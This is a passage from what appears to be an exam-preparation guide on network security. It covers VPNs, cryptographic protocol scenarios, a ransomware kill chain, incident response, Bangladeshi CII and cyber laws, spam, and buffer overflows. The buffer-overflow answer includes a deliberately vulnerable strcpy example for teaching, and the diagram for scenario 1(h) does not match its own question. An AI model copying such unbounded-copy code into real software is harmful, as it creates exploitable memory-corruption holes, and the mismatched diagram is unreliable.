   - Privacy — the ISP and websites see the VPN server's address, not the user's.
   - Bypassing geographic restrictions and censorship.
   - Safe use of public networks for banking and email.

   - Limitation to state: a VPN secures the connection, not the device. An infected laptop on a VPN carries its malware directly into the corporate network, so endpoint security and posture checking must accompany it.

   কেন VPN ব্যবহার করা হয়
   ![A VPN tunnel protecting traffic as it crosses the public internet](images/vpn-tunnel.webp)

   *কারণগুলো — পাবলিক নেটওয়ার্কে (বিশেষত খোলা Wi-Fi-তে) ট্রাফিক এনক্রিপ্ট করে গোপনীয়তা রক্ষা, দূর থেকে অফিসের অভ্যন্তরীণ সার্ভারে নিরাপদে প্রবেশ, শাখা অফিসগুলোকে এক নেটওয়ার্কে যুক্ত করা, প্রকৃত IP ঠিকানা আড়াল করা, এবং ভাড়া করা লিজড লাইনের তুলনায় অনেক কম খরচে ব্যক্তিগত সংযোগ পাওয়া। (Diagram: GeeksforGeeks, "Virtual Private Network (VPN)".)*

## 8. 2. (a) What are the advantages of using a VPN? (4 marks) *[NTMC Assistant Maintenance Engineer (AME) 06.06.2022 (ET: BPSC)]*

Answer: A VPN (Virtual Private Network) builds an encrypted tunnel over a public network such as the Internet. Its main advantages are secure (encrypted) data transfer, safe remote access to an office network, privacy of the user's IP address and activity, low cost compared with leased lines, and easy scaling.

How it gives these advantages
- The VPN client and the VPN server (or gateway) agree on keys. Every packet is encrypted and put inside another packet (tunnelling), using protocols such as IPsec, SSL/TLS or WireGuard.
- Anyone in the middle (on public Wi-Fi or at the ISP) sees only scrambled data going to the VPN server.

```
 Home PC ==== encrypted tunnel over Internet ==== VPN gateway ---- Office LAN
 (VPN client)                                     (firewall)        (servers)
```

Advantages of using a VPN
- Data security: traffic is encrypted, so passwords and files cannot be read even if packets are captured.
- Safe use of public Wi-Fi: at a cafe or airport, attackers on the same network cannot sniff the data.
- Secure remote access: staff working from home can reach office servers as if they were inside the office (remote-access VPN).
- Branch connectivity at low cost: site-to-site VPN joins branch offices over the normal Internet instead of costly leased lines or MPLS.
- Privacy: websites see the VPN server's IP address, not the user's real one; the ISP cannot see which sites are visited.
- Data integrity and authentication: IPsec checks that packets are not changed on the way and that both ends are genuine.
- Scalability: new users or branches can be added just by giving them VPN access.
- Access control: the company can allow only VPN users into sensitive systems.

Example
A bank officer at home connects to the bank's VPN with username, password and OTP. Then she can open the core banking system safely, even though she is using her home Internet.

Points to note
- A VPN can slow the connection a little because of encryption and the extra trip to the VPN server.
- A VPN does not stop malware or phishing; antivirus and user care are still needed.
- Two main types: remote-access VPN (one user to network) and site-to-site VPN (network to network).

# Cryptography & Network Security Scenarios (4)

## 1. Cryptography and Network Security Scenario: [BSCCPL AME 21-08-2026 (BUET)] Cox's Bazar wants to send confidential information to Kuakata through an insecure network. Cox's Bazar first generates a hash value using a Hash Function (H). The message, hash value, and routing data are combined and encrypted using Kuakata's Public Key (Ku). The encrypted ciphertext is transmitted through the network. During transmission, an attacker positioned between Cox's Bazar and Kuakata intercepts the encrypted data. The attacker captures the ciphertext and deliberately blocks it so that Kuakata never receives the message. However, the attacker is unable to read or decrypt the original message because Kuakata's Private Key (\text{Ku}^{-1}) is not available to the attacker. Kuakata is expected to decrypt the received ciphertext using its Private Key (\text{Ku}^{-1}) and verify the integrity of the message using the hash value whenever the message is successfully delivered. Questions: (a) Is there any digital signature? (b) Identify attack. (c) How to identify origin of the? (d) How to manage the attack. (e) Does the described communication provide a Digital Signature? Give reasons. If not, explain how Cox's Bazar can add a Digital Signature using Cox's Bazar's Private Key (\text{Kc}^{-1}) and verification using Cox's Bazar's Public Key (\text{Kc}). (f) Which security services are provided by the system among Confidentiality, Integrity, Authentication, Non-repudiation, and Availability? (g) Suggest suitable techniques or mechanisms to protect the communication against the attack identified in question (b). (h) Draw a complete communication diagram showing \text{Message} \to \text{Hash} \to \text{Routing Data} \to \text{Encryption with Ku} \to \text{Attacker} \to \text{Kuakata} \to \text{Decryption with } \text{Ku}^{-1}, and indicate the keys used in each stage.

Answer:

   (a) and (e) Is there a digital signature? — No.
   - The hash is encrypted with Kuakata's PUBLIC key (Ku), not Cox's Bazar's PRIVATE key (Kc⁻¹). A signature requires the sender's private key; since Ku is public, anyone could have produced this ciphertext. The hash only gives integrity, not proof of origin.

   How to add a proper signature
   - Cox's Bazar computes `h = H(Message)`, signs it with its own private key: `Signature = E(h, Kc⁻¹)`, then encrypts message+signature with Ku.
   - Kuakata decrypts with Ku⁻¹, decrypts the signature with Cox's Bazar's public key Kc to recover h, re-hashes the message, and compares — a match now proves origin, integrity and non-repudiation.

   (b) Attack — Denial of Service (an interruption attack).
   - The attacker blocks the ciphertext so it never reaches Kuakata; this is active, attacks AVAILABILITY (not confidentiality/integrity), though the attacker's position is also a Man-in-the-Middle placement.

   (c) Identifying the origin
   - As described, origin cannot be verified — there's no sender authentication. Fix: add a digital signature with Kc⁻¹/Kc verified via a CA certificate; supporting mechanisms: MAC with a shared key, mutual TLS, nonce/timestamp against replay.

   (d) and (g) Managing the attack
   - Acknowledgement + timeout + retransmission (as TCP does), with sequence numbers to detect drops.
   - Redundant paths / dual-ISP routes, so blocking one link doesn't stop delivery.
   - Heartbeat/keep-alive and IDS/IPS monitoring to detect the interception point; IPsec for anti-replay/integrity of the channel; out-of-band confirmation for critical messages.
   - Note: cryptography cannot PREVENT a DoS — encryption protects content, not delivery; only redundancy and detection address availability.

   (f) Security services provided

   | Service | Provided? | Reason |
   |---|---|---|
   | Confidentiality | Yes | Encrypted with Ku; only Ku⁻¹ can decrypt, and the attacker does not have it |
   | Integrity | Yes | The hash allows Kuakata to detect any alteration — but only IF the message arrives |
   | Authentication | No | No sender private key is used, so origin is unproven |
   | Non-repudiation | No | Requires a digital signature, which is absent |
   | Availability | No | The attacker successfully blocked delivery |

   (h) Complete communication diagram

   ```
   Cox's Bazar (sender)                          Dhaka HQ (receiver)

   Message M
      |
      |--> h = H(M)            SHA-256 hash, for INTEGRITY
      |
      |--> sig = E(h, K_priv_sender)    signed with the SENDER'S PRIVATE key
      |                                 for AUTHENTICATION + NON-REPUDIATION
      v
   Combine:  M + sig + routing data
      |
      |--> C = E(M + sig, K_session)    AES-256, for CONFIDENTIALITY
      |
      |--> E(K_session, K_pub_receiver) the session key itself, locked with the
      |                                 RECEIVER'S PUBLIC key  (key exchange)
      v
   Send  [ encrypted session key | C ]  over the network
                                                    |
                                                    v
                                  1. Decrypt K_session with K_priv_receiver
                                  2. Decrypt C with K_session  -> M + sig
                                  3. Decrypt sig with K_pub_sender -> h
                                  4. Recompute H(M); if it equals h, the
                                     message is authentic and unaltered.

   Which goal each step serves
     Confidentiality  - AES session encryption
     Integrity        - the SHA-256 hash
     Authentication   - the signature made with the sender's private key
     Non-repudiation  - only the sender holds that private key
     Key distribution - the session key is sent under the receiver's public key
   ```

   Keys used at each stage

   | Stage | Key used | Purpose |
   |---|---|---|
   | Hashing | None | Integrity check value |
   | Encryption at Cox's Bazar | Ku — Kuakata's public key | Confidentiality |
   | Decryption at Kuakata | Ku⁻¹ — Kuakata's private key | Recover the plaintext |
   | Signature (MISSING, should be added) | Kc⁻¹ — Cox's Bazar's private key | Authentication and non-repudiation |
   | Signature verification (MISSING) | Kc — Cox's Bazar's public key | Confirm origin |

   - Design flaw summary: the scheme gives confidentiality and integrity but no authentication, and no defence against interruption. A signature with Kc⁻¹ fixes the first gap; acknowledgement plus path redundancy addresses the second.

## 2. Explain Cyber Attack Scenario- *[DPDC Junior Assistant Manager (JAM) 27.06.2025 CMPCT 1441 (ET: BUET)]*

Answer: The specific scenario wasn't given with the question, so a representative ransomware attack on a power-distribution utility is described, following the Cyber Kill Chain.

   Stage 1 — Reconnaissance: attacker gathers employee names, email formats and vendor relationships from the company website, LinkedIn and public tenders.
   Stage 2 — Weaponisation & Delivery: a spear-phishing email with a malicious invoice attachment, impersonating a known vendor, is sent to finance/procurement staff.
   Stage 3 — Exploitation: an employee opens it; a macro exploits an unpatched vulnerability and downloads the payload.
   Stage 4 — Installation: malware persists via a scheduled task/registry run key and disables antivirus.
   Stage 5 — Command & Control: the infected host beacons to the attacker's C2 server over HTTPS, blending with normal traffic.
   Stage 6 — Lateral movement: credentials harvested (Mimikatz), attacker moves via RDP/SMB across the flat network to domain admin — often over weeks.
   Stage 7 — Actions on objectives: sensitive data (billing, customer records, SCADA config) is exfiltrated, backups/shadow copies deleted, ransomware deployed across all servers, and a ransom note issued threatening data leak.

   Impact
   - Service disruption, financial loss, regulatory reporting duties, reputational damage, and — if OT was reached — risk to power distribution itself.

   Where it could have been stopped

   | Stage | Control |
   |---|---|
   | Delivery | Email filtering, attachment sandboxing, user awareness |
   | Exploitation | Patch management, macro blocking |
   | Installation | EDR, application whitelisting, least privilege |
   | C2 | Egress filtering, DNS monitoring, threat intel |
   | Lateral movement | Network segmentation, MFA, PAM |
   | Objectives | Offline immutable backups, DLP, IT/OT separation |

   - Key lesson: defence in depth means any single layer can break the chain — network segmentation is the single most valuable control, since it stops one compromised workstation from becoming a company-wide outage.

## 3. Imagine yu should design a secure transmission protocol for sending data from one node to another node. You should divide the message in the multiple packets and this packets will be using different path so that any one cannot decrypt the message. *[BDCCL Assistant Manager (Cyber Security) 14.10.2022 CMPCT 756 (ET: N/A)]*

Answer: The design combines secret sharing / message splitting with multipath routing, so capturing traffic on any single path yields nothing useful.

   Design overview
   ```
   SECURE TRANSMISSION PROTOCOL  -  node A to node B

   AT THE SENDER
     1. Generate a random AES-256 session key  K
     2. C = AES-GCM(message, K)                 <- confidentiality + integrity
                                                   (GCM gives both at once)
     3. Split K into n shares using Shamir's Secret Sharing,
        with a threshold of k  (any k of the n shares rebuild K;
        any k-1 shares reveal NOTHING at all)
     4. Send each share over a DIFFERENT path / channel
     5. Sign the whole package with A's private key

   IN TRANSIT
        share 1 ---> path 1 ---\
        share 2 ---> path 2 ----+---> B
        ...                    /
        share n ---> path n --/
        C       ---> main channel ---> B

   AT THE RECEIVER
     6. Verify A's signature         -> authentication, non-repudiation
     7. Collect any k shares         -> rebuild K
     8. Decrypt C with K; GCM's tag  -> proves nothing was altered

   Why it is strong
     - An attacker who taps ONE path gets a share that is mathematically
       useless on its own.
     - Losing up to (n - k) shares still lets B recover the message, so the
       scheme is fault tolerant as well as secure.
     - A fresh K per message means one compromised key exposes one message.
   ```

   Protocol steps
   - **Key establishment** — authenticated key exchange (ECDHE with certificates) to agree a session key; mutual authentication blocks a man-in-the-middle.
   - **Encrypt** — the whole message with AES-256-GCM (confidentiality + integrity in one step).
   - **Split** — apply Shamir's Secret Sharing to produce `n` shares such that any `k` reconstruct the message, but `k−1` reveal nothing (unlike simply cutting the ciphertext, which would leak partial data).
   - **Multipath routing** — send each share over a different network path (different ISP/route/circuit); an attacker needs `k` independent paths compromised at once.
   - **Per-share protection** — each share gets a sequence number, nonce, timestamp and its own HMAC (anti-replay, tamper detection), padded to uniform length against traffic analysis.
   - **Reassembly** — receiver collects any `k` valid shares, verifies the GCM tag, and decrypts; because only `k` of `n` are needed, the scheme also tolerates lost/blocked paths.
   - **ACK/retransmit** — missing shares are re-sent, ideally over a different path.

   Security properties achieved

   | Property | Mechanism |
   |---|---|
   | Confidentiality | AES-256-GCM plus secret sharing |
   | Integrity | GCM authentication tag and per-share HMAC |
   | Authentication | Mutual certificate-based key exchange |
   | Availability | k-of-n threshold tolerates lost or blocked paths |
   | Traffic analysis resistance | Uniform padding, multiple paths, optional dummy traffic |
   | Replay protection | Nonce and timestamp per share |

   - This mirrors how onion routing (Tor), multipath TCP and distributed storage handle the same problem; the cost is added latency/complexity, so it suits high-value, low-volume traffic.

## 4. A server suddenly starts sending abnormal traffic to external systems. Analyze the possible cause and suggest immediate actions. *[Combined Bank Assistant Engineer (IT) / AME 08.05.2026]*

Answer: Sudden abnormal outbound traffic from a server most often means the server is compromised: malware or a botnet agent is using it to attack others, to talk to a command-and-control (C2) server, or to steal (exfiltrate) data. The immediate action is to confirm it, contain the server (isolate it from the network), preserve evidence, find the root cause, and then clean or rebuild the server.

Possible causes
- Botnet / DDoS agent: the server was infected and now floods other systems with traffic on an attacker's order.
- Data exfiltration: an attacker is copying databases or files out to an external host (large uploads, odd hours, unknown IPs, sometimes hidden inside DNS or HTTPS).
- Command-and-control beaconing: malware "calls home" to a C2 server at regular intervals.
- Spam relay or cryptomining malware: the server sends bulk email or mining traffic.
- Misconfiguration or a buggy application: a wrong backup job, a sync loop or an open proxy/relay can also create heavy traffic. This is the non-malicious cause to rule out first.

Immediate actions (step by step)
- Confirm: check monitoring (firewall, NetFlow, IDS alerts). Is this traffic normal for this server? Which destination IPs and ports?
- Identify the process: on the server use `netstat -ano` (Windows) or `ss -tunp` / `lsof -i` (Linux) to map each connection to a process. Record the process name, path, owner and start time.
- Contain: isolate the server. Move it to a quarantine VLAN or block it at the firewall. Block the suspicious destination IPs and domains. Do not just switch it off; memory evidence would be lost.
- Preserve evidence: save logs (system, application, firewall, proxy), take a memory dump and a disk image for forensics.
- Change credentials: reset passwords and keys used on or stored on that server, because they may be stolen.
- Eradicate and recover: remove the malware, patch the hole it used, or better, rebuild the server from a clean image and restore data from a known-good backup. Watch the traffic closely after it returns.
- Report: inform the security team / management, and the regulator (for a bank, as required) if customer data may have leaked.

Simple view of the response

```
 Detect -> Confirm -> Contain -> Preserve evidence -> Eradicate -> Recover -> Lessons learned
 (alert)  (process,  (isolate,   (logs, memory,      (remove,     (rebuild,  (fix root
           dest IP)   block IPs)  disk image)          patch)       monitor)   cause)
```

Points to note
- Blocking one IP alone is not enough. The attacker can switch to another IP; the root cause (how the malware got in) must be found and fixed.
- Use egress filtering (allow only needed outbound ports) and an IDS/IPS so such traffic is caught early.
- Keep logs long enough; without them, the cause of the incident may never be known.

# Critical Information Infrastructure (CII) & Cyber Governance (3)

## 1. What is CII? How many CII organizations? Name 10 CII organization name. *[BEPRC Assistant Programmer 08.08.2026 (ET: N/A)]*

Answer:

   (a) What CII is
   - **Critical Information Infrastructure (CII)** means the computer systems, networks and data whose **destruction or disruption would have a debilitating effect on national security, the economy, public health or public safety**.
   - The idea is that some IT systems are not merely important to their owner — if they stop, the country stops. A bank's ledger, the national ID database, the power-grid control system and the passport system are in that class.
   - In Bangladesh a CII is **declared by government gazette**, issued by the ICT Division, and once declared the organisation carries stricter legal obligations for security, audit and incident reporting.
   - Sectors typically covered: government administration, banking and finance, energy and power, telecommunications, health, transport, water and defence.

   (b) How many CII organisations in Bangladesh
   - The **first gazette, on 21 September 2022**, declared **29 organisations** under section 15 of the Digital Security Act 2018.
   - The list has been **extended by later gazettes**. Reports through 2023–2026 give the running total as 34, then 36; the gazette of **31 August 2026**, issued under the 2026 cyber law, added **Chattogram Port Authority**, which press reports place at **37**.
   - **State the number with its date.** Because the list is extended by gazette whenever a new organisation is added, there is no permanent figure — the safe exam answer is *"29 in the original 2022 gazette, extended since; around 37 as of 2026"*, and the current number should be checked against the latest ICT Division notification.

   (c) Ten CII organisations
   - President's Office
   - Prime Minister's Office
   - Bangladesh Bank
   - National Board of Revenue (NBR)
   - Bangladesh Data Center Company Limited (BDCCL)
   - Election Commission Secretariat (NID Wing)
   - Bangladesh Telecommunication Regulatory Commission (BTRC)
   - Bangladesh Computer Council (BCC)
   - Bangladesh Power Development Board (BPDB)
   - Department of Immigration and Passports

   - Others on the list include the Ministry of Foreign Affairs, Bangladesh Railway, Biman Bangladesh Airlines, Chattogram Port Authority, Titas Gas and several state-owned banks.

   Obligations placed on a CII organisation
   - Appoint a **designated security officer**.
   - Conduct **regular security audits and VAPT** (vulnerability assessment and penetration testing).
   - **Report incidents** to the national CIRT within the prescribed time.
   - Implement the **prescribed security controls** and maintain a **disaster recovery and business continuity plan**.
   - Submit to inspection by the regulator.

   Points to note
   - Declaring an organisation a CII also **restricts what may be published about its systems**, which is why Transparency International Bangladesh and journalists' bodies criticised the 2022 list as being too broad and in tension with the Right to Information Act.
   - Unauthorised access to a CII carries much heavier penalties than access to an ordinary system — that heavier penalty is the main legal effect of the declaration.

## 2. CTC কী? কী কাজে ব্যবহার হয়? *[Assistant Programmer - Department of Immigration & Passports 15.07.2026 CMPCT 1464 (ET: N/A)]*

Answer: **The abbreviation "CTC" as printed is ambiguous** — it has several established meanings and the question gives no context sentence to settle it. The honest answer states the most probable reading and then lists the alternatives.

   Most probable reading in this paper: **Counter Terrorism and Transnational Crime (CTTC)**
   - The **CTTC unit of the Dhaka Metropolitan Police** handles terrorism, transnational organised crime and **cybercrime**.
   - Its **Cyber Crime Investigation Division** investigates online fraud, hacking, account takeover, cyberbullying, blackmail using private images, and online radicalisation. It is the unit a citizen deals with when reporting a cybercrime in Dhaka.
   - Why this is the likely intended answer: the question appears in a **cyber security** section of a paper set by the **Department of Immigration and Passports**, and CTTC is the agency that links those two subjects.

   The other possible readings

| Expansion | Field | Used for |
|---|---|---|
| **Counter Terrorism Centre / CTTC** | law enforcement | terrorism and cybercrime investigation — **most likely here** |
| **Certificate of Travel / Travel Clearance Certificate** | immigration | a one-time travel document issued in place of a passport, for example to return a citizen who has lost their passport abroad |
| **Cost To Company** | human resources | the total annual cost of employing a person — salary plus every benefit |
| **Centralised Traffic Control** | railways | signalling control of a whole rail section from one centre |
| **Click Through Conversion** | digital marketing | a conversion counted after an ad click |

   How to answer a question like this in an exam
   - Say plainly that the abbreviation has more than one meaning, give the one that fits the paper's subject, explain its function, and list the main alternatives in one line each. That is a complete answer; guessing one meaning silently is not.

   Points to note
   - Related Bangladeshi bodies worth naming alongside CTTC: the **Cyber Crime Investigation Division of CID**, the **BGD e-GOV CIRT** (the national computer incident response team), and the **Digital Security Agency** created under the cyber-security legislation.

## 3. (c) Briefly write about the cybersecurity laws of Bangladesh. *[NPCBL Sub-Assistant Engineer (Cyber Security Analyst) 11.07.2026 (ET: N/A)]*

Answer: Bangladesh's cyber law has been rewritten repeatedly, so the **sequence** is what the question is really testing.

   (a) ICT Act 2006 — Information and Communication Technology Act
   - The **first comprehensive law**. It gave legal recognition to **electronic records and digital signatures**, established the **Controller of Certifying Authorities (CCA)**, and created offences for hacking, data theft and publishing obscene material electronically.
   - Its **section 57** was heavily criticised for restricting free expression, and it was eventually repealed.

   (b) Digital Security Act 2018 (DSA)
   - Replaced the controversial provisions of the ICT Act.
   - Created the **Digital Security Agency**, the national **Computer Incident Response Team (CIRT)** and a **Digital Security Council**.
   - **Section 15** provided for declaring **Critical Information Infrastructure**; 29 organisations were gazetted under it in 2022.
   - Covered illegal access, digital forgery, identity fraud, cyber terrorism and defamation.
   - Drew sustained criticism from journalists and rights groups for vaguely defined speech offences and non-bailable provisions.

   (c) Cyber Security Act 2023
   - Enacted **13 September 2023**, replacing the DSA. It kept the CII framework and the CIRT, made several offences **bailable** and reduced some penalties — but critics argued the core speech provisions were carried over largely unchanged.

   (d) Cyber Security Ordinance 2025
   - Gazetted on **21 May 2025**, the interim government **repealed the Cyber Security Act 2023** and replaced it with this ordinance. Around **nine of the most criticised speech-related sections were dropped**, and a very large share of pending cases lapsed as a result.
   - Some sources call the same instrument the **Cyber Protection Ordinance 2025** or the Cyber Safety Ordinance; the gazette name is Cyber Security Ordinance, 2025.

   (e) The 2026 Act
   - In **2026 the ordinance was replaced by an Act of Parliament**, and a further **amendment bill was under review** later the same year.
   - **Honest caution for the exam:** press and official sources use **different names** for this instrument — "Cyber Security Act, 2026" and "Cyber Protection Act, 2026" both appear, with different enactment dates reported. Write the sequence **ICT Act 2006 → DSA 2018 → CSA 2023 → Ordinance 2025 → the 2026 Act**, and say that the current instrument should be confirmed against the Bangladesh Gazette or `bdlaws.minlaw.gov.bd`, rather than stating a name and number you cannot verify.

   Other relevant instruments

| Law / instrument | What it covers |
|---|---|
| **Bangladesh Telecommunication Regulation Act 2001** | telecom and internet service regulation, licensing, lawful interception |
| **Bangladesh Bank ICT Security Guideline** | mandatory security standards for banks and financial institutions — data centres, access control, incident reporting, disaster recovery |
| **Pornography Control Act 2012** | production and distribution of pornographic content, including online |
| **Right to Information Act 2009** | citizens' access to public information; it sits in tension with the CII secrecy provisions |
| **Evidence (Amendment) Act 2022** | admissibility of digital evidence in court |
| **Data protection law** | still in draft after several years; Bangladesh has **no** comprehensive personal-data-protection statute yet |

   Points to note
   - The pattern across all four rewrites is the same tension: **genuine cyber-security need on one side, freedom of expression on the other.** Each new law narrowed the speech offences a little further.
   - The institutions are more stable than the statutes: the **CCA**, the **Digital Security Agency** and **BGD e-GOV CIRT** have survived every change of name.
   - *(Position as of 2026.)*

# Email & Messaging Security (Spam, Phishing) (3)

## 1. Unsoliciated email is called? *[BARI Assistant Maintenance Engineer 10.05.2024 CMPCT 1462 (ET: N/A)]*

Answer: Unsolicited email is called SPAM (also called junk email or Unsolicited Bulk Email, UBE).

   - Spam is unwanted email sent in bulk to a large number of recipients who never requested it, usually for advertising, scams or malware distribution.
   - The name comes from a Monty Python sketch in which the word "spam" is repeated endlessly, drowning out everything else.

   Types of spam
   - Commercial spam — unwanted advertising.
   - Phishing email — impersonating a trusted organisation to steal credentials. This is spam with criminal intent.
   - Malware spam — carrying an infected attachment or link.
   - Scam email — advance-fee fraud, lottery and inheritance scams.
   - Spam in other channels — SMS spam, comment spam, and social media spam.

   Anti-spam measures
   - Spam filters using content analysis, Bayesian filtering and machine learning.
   - SPF, DKIM and DMARC — DNS-based checks that verify the sender domain and block spoofing.
   - Blacklists (RBL) of known spam-sending IP addresses.
   - Greylisting — temporarily rejecting the first delivery attempt, which most spam senders never retry.
   - CAPTCHA on sign-up forms, and never publishing an email address in plain text on a web page.
   - Not clicking "unsubscribe" on genuine spam, since it confirms the address is live.

## 2. If you downloaded the email, you will be able to face the problem. Which attack do you face? *[BCC Assistant Programmer 11.11.2023 CMPCT 546 (ET: N/A)]*

Answer: Downloading or opening an email attachment from an unknown source most commonly leads to a Malware attack, delivered through a Phishing email.

   The specific attacks faced
   - Malware infection — the attachment carries a virus, trojan, spyware or ransomware that installs when opened.
   - Phishing — a link in the email leads to a fake login page that captures credentials.
   - Ransomware — the most damaging outcome; files are encrypted and a ransom demanded. The overwhelming majority of ransomware infections begin with an email attachment.
   - Trojan / backdoor installation — giving the attacker remote control.
   - Keylogger — recording passwords as they are typed.
   - Macro attack — a Word or Excel file whose macro downloads the real payload when macros are enabled.
   - Drive-by download — merely visiting the linked page installs malware through a browser vulnerability.

   Warning signs of a malicious email
   - Unexpected attachment, especially `.exe`, `.zip`, `.js`, `.scr` or a document asking to "Enable Content".
   - Urgent or threatening language, generic greeting, spelling errors.
   - Sender address slightly different from the genuine domain.
   - A link whose displayed text does not match its actual destination.

   Prevention
   - Do not open unexpected attachments, even from a known sender whose account may be compromised.
   - Verify through a separate channel before acting.
   - Keep antivirus and the operating system updated.
   - Disable macros by default.
   - Use email filtering with attachment sandboxing.
   - Maintain backups, so a ransomware infection is recoverable.

## 3. e) What is email? What precautions can be taken to prevent unnecessary and unwanted e-mails? *[Ministry of Finance Programmer 2013 CMPCT 1272 (ET: N/A)]*

Answer:

   (a) Email
   - Electronic mail is a method of exchanging digital messages over a computer network. A message is composed by the sender, transmitted through mail servers, and stored in the recipient's mailbox until read.
   - Protocols: SMTP (port 25/587) sends mail; POP3 (port 110) downloads it to one device; IMAP (port 143) keeps it on the server and synchronises across devices.
   - Components: sender and recipient addresses, subject, body, attachments, and headers carrying routing information.

   (b) Precautions against unwanted email (spam)

   Technical measures
   - Enable the spam filter in the mail client or server; modern filters use Bayesian and machine-learning classification.
   - Configure SPF, DKIM and DMARC on your own domain, which prevents others spoofing it and improves your delivery reputation.
   - Use blacklists (RBL) to reject mail from known spam sources.
   - Greylisting — temporarily reject first delivery attempts; genuine servers retry, most spam senders do not.
   - Attachment scanning and sandboxing at the mail gateway.
   - Block dangerous attachment types (`.exe`, `.scr`, `.js`) at the gateway.

   Behavioural measures
   - Never publish your email address in plain text on a website; use an image or an obfuscated form, since spammers harvest addresses with crawlers.
   - Do not reply to spam or click its unsubscribe link — it confirms the address is live and increases the volume.
   - Use a secondary address for online registrations and newsletters, keeping the primary address private.
   - Read privacy policies before giving an address to a website.
   - Do not forward chain emails, which circulate address lists.
   - Use disposable or alias addresses for one-off sign-ups.

   Organisational measures
   - Staff awareness training on recognising phishing.
   - A clear reporting mechanism for suspicious email.
   - Regular review of filter effectiveness and false positives.

# Buffer Overflow & Software Vulnerabilities (1)

## 1. Explain buffer overflow attack with an example. *[BTCL Assistant Manager (Technical) 2023 CMPCT 592 (ET: BUET)]*

Answer: A buffer overflow occurs when a program writes more data into a fixed-size buffer than it can hold, so the excess spills into adjacent memory — an attacker exploits this to overwrite critical values and hijack execution.

   Why it happens
   - C/C++ do no automatic bounds checking. Functions like `gets()`, `strcpy()`, `scanf("%s")` copy until a terminator, regardless of destination size.

   Vulnerable example
   ```c
   void vulnerable(char *input) {
       char buffer[10];        // only 10 bytes reserved
       strcpy(buffer, input);  // no length check -- the flaw
   }
   ```
   - A 100-character input writes 90 bytes past the end of `buffer`.

   Stack layout
   ```
   Higher addresses
   +---------------------------+
   |  Return address           |  <-- overwriting this hijacks execution
   +---------------------------+
   |  Saved base pointer (EBP) |
   +---------------------------+
   |  buffer[10]               |  <-- overflow starts here, grows upward
   +---------------------------+
   Lower addresses
   ```

   How the attack works
   - The attacker supplies input longer than the buffer; the excess overwrites the saved base pointer, then the return address, pointing it at injected shellcode. When the function returns, the CPU jumps there and runs the attacker's code — typically spawning a shell with the program's privileges.

   Consequences
   - Arbitrary code execution, privilege escalation, denial of service (crash), data corruption. Classic examples: the Morris Worm, Code Red, SQL Slammer.

   Prevention
   - Use bounded functions (`strncpy`, `fgets`, `snprintf`), validate input length, and prefer memory-safe languages (Java, Python, Rust, C#) that bounds-check automatically.
   - Compiler/OS defenses: stack canaries (detect an altered return address before returning), ASLR (randomises addresses), DEP/NX bit (marks the stack non-executable), plus `-fstack-protector` warnings.
   - Process: static analysis, fuzzing, and code review of memory-copy operations.
